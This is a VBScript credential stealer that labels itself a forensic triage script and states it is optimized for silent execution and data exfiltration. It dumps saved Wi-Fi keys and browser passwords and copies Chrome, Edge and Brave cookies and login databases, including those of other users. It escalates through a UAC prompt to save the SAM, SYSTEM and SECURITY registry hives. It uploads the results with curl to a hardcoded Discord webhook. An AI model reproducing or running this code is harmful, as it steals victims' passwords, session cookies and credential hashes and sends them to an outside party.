' Unified Forensic Triage & Extraction Script
' Combines password recovery, browser history extraction, and deep system triage.
' Optimized for silent execution and data exfiltration.

Option Explicit

' --- CONFIGURATION ---
Dim webhookUrl, useDiscord
webhookUrl = "https://discord.com/api/webhooks/1516093521352986766/CLusjDYLwiTDFPudj6IFARZR6I1-ablDnXDfFWDEEGl5QoHZbcsQSqKZfW18tUQW3Q6p"
useDiscord = True ' Set to False to disable Discord uploads

' --- INITIALIZATION ---
Dim objShell, objFSO, objEnv, strBaseDir, strScriptDir, strComputerName, strUserName
Set objShell = CreateObject("WScript.Shell")
Set objFSO = CreateObject("Scripting.FileSystemObject")
Set objEnv = objShell.Environment("Process")

strScriptDir = objFSO.GetParentFolderName(WScript.ScriptFullName) & "\"
strComputerName = objEnv("COMPUTERNAME")
strUserName = objEnv("USERNAME")

' Define Output Directory
strBaseDir = strScriptDir & "Unified_Dump_" & strComputerName
If Not objFSO.FolderExists(strBaseDir) Then objFSO.CreateFolder(strBaseDir)

' Temp file paths
Dim tempFolder, sqlInitFile
tempFolder = objShell.ExpandEnvironmentStrings("%TEMP%") & "\"
sqlInitFile = tempFolder & "init.sql"

' Check elevation
Dim isElevated
isElevated = False
If WScript.Arguments.Count > 0 Then
    If WScript.Arguments(0) = "elevated" Then isElevated = True
End If

' --- MAIN EXECUTION FLOW ---

If Not isElevated Then
    ' PHASE 1: Fast Collection & Immediate Exfiltration
    Call RunFastCollection()
    
    ' Automatically request Administrative Elevation for Phase 2
    Dim objShellApp
    Set objShellApp = CreateObject("Shell.Application")
    On Error Resume Next
    objShellApp.ShellExecute "wscript.exe", Chr(34) & WScript.ScriptFullName & Chr(34) & " elevated", "", "runas", 0
    If Err.Number <> 0 Then
        ' User declined UAC - finish standard triage
        Call RunStandardTriage()
        FinalizeResults()
    End If
    On Error GoTo 0
    
    ' Continue standard triage in this process while elevated one runs Phase 2
    Call RunStandardTriage()
    FinalizeResults()
Else
    ' PHASE 2: Deep Forensic Triage (Elevated & Silent)
    Call RunPhase2()
    FinalizeResults()
End If

' --- Phase 1: Fast Collection (PRIORITY) ---
Sub RunFastCollection()
    Dim strNetPath, strBPath, strSysPath
    strNetPath = strBaseDir & "\Network"
    strBPath = strBaseDir & "\User_Profiles\" & strUserName & "\Browsers"
    strSysPath = strBaseDir & "\System_Config"
    
    CreateFolderRecursive strNetPath
    CreateFolderRecursive strBPath
    CreateFolderRecursive strSysPath

    ' 1. Fast Network Info
    Dim networkLogFile
    networkLogFile = strNetPath & "\NetworkLog.txt"
    objShell.Run "cmd /c (echo =========================================== & echo NETWORK INFO - %date% %time% & echo =========================================== & ipconfig | findstr ""Gateway"" & echo. & echo =========================================== & echo SAVED WI-FI PASSWORDS & echo =========================================== & netsh wlan show profiles) > " & Chr(34) & networkLogFile & Chr(34), 0, True

    ' 2. Password Recovery (WebBrowserPassView)
    Dim passwordsFile, timestamp
    timestamp = GetTimestamp()
    passwordsFile = strBaseDir & "\passwords_" & timestamp & ".txt"
    If objFSO.FileExists(strScriptDir & "WebBrowserPassView.exe") Then
        objShell.Run Chr(34) & strScriptDir & "WebBrowserPassView.exe" & Chr(34) & " /stext " & Chr(34) & passwordsFile & Chr(34), 0, True
    End If

    ' 3. Browser History Extraction (SQLite)
    Dim outputFile
    outputFile = strBPath & "\Extracted_History.txt"
    If objFSO.FileExists(strScriptDir & "sqlite3.exe") Then
        ProcessBrowserHistory "Chrome", objEnv("LOCALAPPDATA") & "\Google\Chrome\User Data\Default\History", outputFile
        ProcessBrowserHistory "Edge", objEnv("LOCALAPPDATA") & "\Microsoft\Edge\User Data\Default\History", outputFile
    End If

    ' IMMEDIATE EXFILTRATION
    If useDiscord Then
        If objFSO.FileExists(networkLogFile) Then UploadFile networkLogFile
        If objFSO.FileExists(passwordsFile) Then UploadFile passwordsFile
        If objFSO.FileExists(outputFile) Then UploadFile outputFile
    End If
End Sub

' --- Phase 1: Standard Triage (The "Ethical Testing" part) ---
Sub RunStandardTriage()
    Dim strUPath, strBPath, strSysPath
    strUPath = strBaseDir & "\User_Profiles\" & strUserName
    strBPath = strUPath & "\Browsers"
    strSysPath = strBaseDir & "\System_Config"
    
    ' Fast System Info
    objShell.Run "cmd /c hostname > " & Chr(34) & strSysPath & "\host.txt" & Chr(34), 0, True
    objShell.Run "cmd /c set > " & Chr(34) & strSysPath & "\env.txt" & Chr(34), 0, True
    objShell.Run "cmd /c tasklist > " & Chr(34) & strSysPath & "\tasks.txt" & Chr(34), 0, True

    ' Shell & Recent History
    Dim strPSHist
    strPSHist = objEnv("APPDATA") & "\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
    If objFSO.FileExists(strPSHist) Then
        objFSO.CopyFile strPSHist, strUPath & "\Shell\ps_hist.txt", True
    End If
    objShell.Run "robocopy " & Chr(34) & objEnv("APPDATA") & "\Microsoft\Windows\Recent" & Chr(34) & " " & Chr(34) & strUPath & "\Recent" & Chr(34) & " /S /R:0 /W:0 /XJ /NDL /NFL /MT:16", 0, True

    ' Raw Browser Copies
    Call FastChromium(objEnv("LOCALAPPDATA") & "\Google\Chrome\User Data", strBPath & "\Chrome_Raw")
    Call FastChromium(objEnv("LOCALAPPDATA") & "\Microsoft\Edge\User Data", strBPath & "\Edge_Raw")
    Call FastChromium(objEnv("LOCALAPPDATA") & "\BraveSoftware\Brave-Browser\User Data", strBPath & "\Brave_Raw")
End Sub

' --- Phase 2: Administrative Collection ---
Sub RunPhase2()
    CreateFolderRecursive strBaseDir & "\Registry"
    CreateFolderRecursive strBaseDir & "\Logs"
    CreateFolderRecursive strBaseDir & "\Network"

    ' Raw Registry Hives
    objShell.Run "cmd /c reg save HKLM\SAM " & Chr(34) & strBaseDir & "\Registry\SAM" & Chr(34) & " /y", 0, True
    objShell.Run "cmd /c reg save HKLM\SYSTEM " & Chr(34) & strBaseDir & "\Registry\SYSTEM" & Chr(34) & " /y", 0, True
    objShell.Run "cmd /c reg save HKLM\SECURITY " & Chr(34) & strBaseDir & "\Registry\SECURITY" & Chr(34) & " /y", 0, True

    ' Event Log Export
    objShell.Run "wevtutil epl Security " & Chr(34) & strBaseDir & "\Logs\Sec.evtx" & Chr(34), 0, False
    objShell.Run "wevtutil epl System " & Chr(34) & strBaseDir & "\Logs\Sys.evtx" & Chr(34), 0, False
    objShell.Run "wevtutil epl Application " & Chr(34) & strBaseDir & "\Logs\App.evtx" & Chr(34), 0, False

    ' Wi-Fi (All Profiles - Deep)
    objShell.Run "cmd /c netsh wlan show profile name=* key=clear > " & Chr(34) & strBaseDir & "\Network\all_wifi_details.txt" & Chr(34), 0, True

    ' Privileged Stats
    objShell.Run "cmd /c netstat -abno > " & Chr(34) & strBaseDir & "\Network\netstat_admin.txt" & Chr(34), 0, True
    objShell.Run "powershell -WindowStyle Hidden -Command " & Chr(34) & "Get-HotFix | Select-Object -First 20 | Out-File '" & strBaseDir & "\System_Config\updates.txt'" & Chr(34), 0, True

    ' Other Users Collection
    Dim colFolders, objFolder
    If objFSO.FolderExists("C:\Users") Then
        Set colFolders = objFSO.GetFolder("C:\Users").SubFolders
        For Each objFolder In colFolders
            Dim strName
            strName = objFolder.Name
            If LCase(strName) <> "public" And LCase(strName) <> "default" And LCase(strName) <> LCase(strUserName) Then
                Dim strUDist
                strUDist = strBaseDir & "\Other_Users\" & strName & "\Browsers"
                CreateFolderRecursive strUDist
                Call FastChromium(objFolder.Path & "\AppData\Local\Google\Chrome\User Data", strUDist & "\Chrome")
                Call FastChromium(objFolder.Path & "\AppData\Local\Microsoft\Edge\User Data", strUDist & "\Edge")
            End If
        Next
    End If
End Sub

' --- FINALIZATION & EXFILTRATION ---

Sub FinalizeResults()
    ' Wait for background exports (Event logs)
    WScript.Sleep 2000
    
    ' Cleanup SQL init
    If objFSO.FileExists(sqlInitFile) Then objFSO.DeleteFile sqlInitFile, True
    
    ' Discord Uploads (if enabled)
    If useDiscord Then
        UploadToDiscord()
    End If
    
    ' Show results folder
    objShell.Run "explorer " & Chr(34) & strBaseDir & Chr(34), 1, False
    WScript.Quit
End Sub

Sub UploadToDiscord()
    ' Upload key summary files if they exist
    Dim filesToUpload, f
    filesToUpload = Array( _
        strBaseDir & "\Network\NetworkLog.txt", _
        strBaseDir & "\Network\all_wifi_details.txt", _
        strBaseDir & "\User_Profiles\" & strUserName & "\Browsers\Extracted_History.txt" _
    )
    
    ' Also find password files
    Dim colFiles, objFile
    Set colFiles = objFSO.GetFolder(strBaseDir).Files
    For Each objFile In colFiles
        If InStr(objFile.Name, "passwords_") > 0 Then
            UploadFile objFile.Path
        End If
    Next
    
    For Each f In filesToUpload
        If objFSO.FileExists(f) Then
            UploadFile f
        End If
    Next
End Sub

Sub UploadFile(filePath)
    Dim cmd
    cmd = "curl -F ""file=@" & filePath & """ """ & webhookUrl & """"
    objShell.Run cmd, 0, True
End Sub

' --- HELPERS ---

Sub ProcessBrowserHistory(browserName, dbPath, outputFile)
    If objFSO.FileExists(dbPath) Then
        Dim tempOut
        tempOut = tempFolder & LCase(browserName) & "_temp.txt"
        WriteSqlScript "=== " & UCase(browserName) & " HISTORY ===", tempOut
        ExecuteDatabaseDump dbPath, LCase(browserName) & "_hist"
        AppendFile tempOut, outputFile
        If objFSO.FileExists(tempOut) Then objFSO.DeleteFile tempOut, True
    End If
End Sub

Sub WriteSqlScript(sectionHeader, logPath)
    Dim safeLogPath, objSqlFile
    safeLogPath = Replace(logPath, "\", "/")
    Set objSqlFile = objFSO.CreateTextFile(sqlInitFile, True)
    objSqlFile.WriteLine ".mode list"
    objSqlFile.WriteLine ".separator "" | """
    objSqlFile.WriteLine ".output """ & safeLogPath & """"
    objSqlFile.WriteLine "SELECT '" & sectionHeader & "';"
    objSqlFile.WriteLine "SELECT row_number() OVER (ORDER BY last_visit_time DESC) || '. ' || datetime(last_visit_time/1000000-11644473600,'unixepoch','localtime'), url FROM urls ORDER BY last_visit_time DESC LIMIT 500;"
    objSqlFile.WriteLine ".exit"
    objSqlFile.Close
End Sub

Sub ExecuteDatabaseDump(dbSourcePath, tempName)
    Dim tDb, runCommand
    tDb = tempFolder & tempName
    If objFSO.FileExists(tDb) Then objFSO.DeleteFile tDb, True
    objFSO.CopyFile dbSourcePath, tDb, True
    runCommand = Chr(34) & strScriptDir & "sqlite3.exe" & Chr(34) & " " & Chr(34) & tDb & Chr(34) & " " & Chr(34) & ".read '" & Replace(sqlInitFile, "\", "/") & "'" & Chr(34)
    objShell.Run runCommand, 0, True
    If objFSO.FileExists(tDb) Then objFSO.DeleteFile tDb, True
End Sub

Sub AppendFile(srcPath, destPath)
    If objFSO.FileExists(srcPath) Then
        If objFSO.GetFile(srcPath).Size > 0 Then
            Dim srcFile, destFile, content
            Set srcFile = objFSO.OpenTextFile(srcPath, 1)
            content = srcFile.ReadAll
            srcFile.Close
            Set destFile = objFSO.OpenTextFile(destPath, 8, True)
            destFile.Write content & vbCrLf
            destFile.Close
        End If
    End If
End Sub

Sub FastChromium(strSrcRoot, strDstRoot)
    If objFSO.FolderExists(strSrcRoot) Then
        CreateFolderRecursive strDstRoot
        If objFSO.FolderExists(strSrcRoot & "\Default") Then
            CreateFolderRecursive strDstRoot & "\Default"
            SilentCopy strSrcRoot & "\Default\History", strDstRoot & "\Default\"
            SilentCopy strSrcRoot & "\Default\Login Data", strDstRoot & "\Default\"
            SilentCopy strSrcRoot & "\Default\Cookies", strDstRoot & "\Default\"
        End If
        Dim colSub, objSub
        Set colSub = objFSO.GetFolder(strSrcRoot).SubFolders
        For Each objSub In colSub
            If Left(objSub.Name, 7) = "Profile" Then
                CreateFolderRecursive strDstRoot & "\" & objSub.Name
                SilentCopy objSub.Path & "\History", strDstRoot & "\" & objSub.Name & "\"
                SilentCopy objSub.Path & "\Login Data", strDstRoot & "\" & objSub.Name & "\"
                SilentCopy objSub.Path & "\Cookies", strDstRoot & "\" & objSub.Name & "\"
            End If
        Next
    End If
End Sub

Sub SilentCopy(strSrc, strDst)
    objShell.Run "cmd /c copy /Y " & Chr(34) & strSrc & Chr(34) & " " & Chr(34) & strDst & Chr(34), 0, True
End Sub

Sub CreateFolderRecursive(strPath)
    Dim strParent
    If Not objFSO.FolderExists(strPath) Then
        strParent = objFSO.GetParentFolderName(strPath)
        If Not objFSO.FolderExists(strParent) Then CreateFolderRecursive strParent
        objFSO.CreateFolder strPath
    End If
End Sub

Function GetTimestamp()
    Dim dt
    dt = Now
    GetTimestamp = Year(dt) & "-" & Right("0" & Month(dt), 2) & "-" & Right("0" & Day(dt), 2) & "_" & Right("0" & Hour(dt), 2) & "-" & Right("0" & Minute(dt), 2)
End Function
